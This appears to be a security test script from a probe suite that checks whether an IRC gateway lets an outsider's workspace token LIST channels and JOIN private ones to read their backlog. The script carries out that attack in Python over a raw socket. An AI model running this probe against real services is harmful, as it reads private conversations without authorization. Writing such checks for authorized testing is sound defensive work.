#!/usr/bin/env bash
# The IRC gateway authenticates with a workspace bearer token. If it does not
# re-check channel membership, an outsider can LIST channels and JOIN private
# ones to read their backlog. Discovery is done over IRC itself (LIST), so no ids
# are hardcoded. Implemented in python3 for raw socket control.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
H=$(irc_host); P=$(irc_port)
IRC_TOKEN="$t" IRC_H="$H" IRC_P="$P" python3 -I - <<'PY' | flags
import os,socket,time,re
tok=os.environ["IRC_TOKEN"]; host=os.environ["IRC_H"]; port=int(os.environ["IRC_P"])
if not tok:
    raise SystemExit(0)
try:
    s=socket.create_connection((host,port),timeout=5)
except Exception:
    raise SystemExit(0)
s.settimeout(4)
def send(x): 
    try: s.sendall((x+"\r\n").encode())
    except Exception: pass
def pump(t=2.0):
    end=time.time()+t; buf=b""
    while time.time()<end:
        try: d=s.recv(4096)
        except Exception: break
        if not d: break
        buf+=d
        for line in buf.split(b"\r\n"):
            if line.startswith(b"PING"):
                send("PONG "+line.decode(errors="replace").split(" ",1)[-1])
    return buf.decode(errors="replace")
send(f"PASS {tok}"); send("NICK attacker"); send("USER attacker 0 * :a")
out=pump(2.0)
# discover channels via LIST, then join each and read backlog
send("LIST"); out+=pump(2.0)
chans=set(re.findall(r"#\S+", out))
for c in sorted(chans):
    send(f"JOIN {c}"); out+=pump(1.0)
    send(f"TOPIC {c}"); out+=pump(0.5)
print(out)
try: s.close()
except Exception: pass
PY
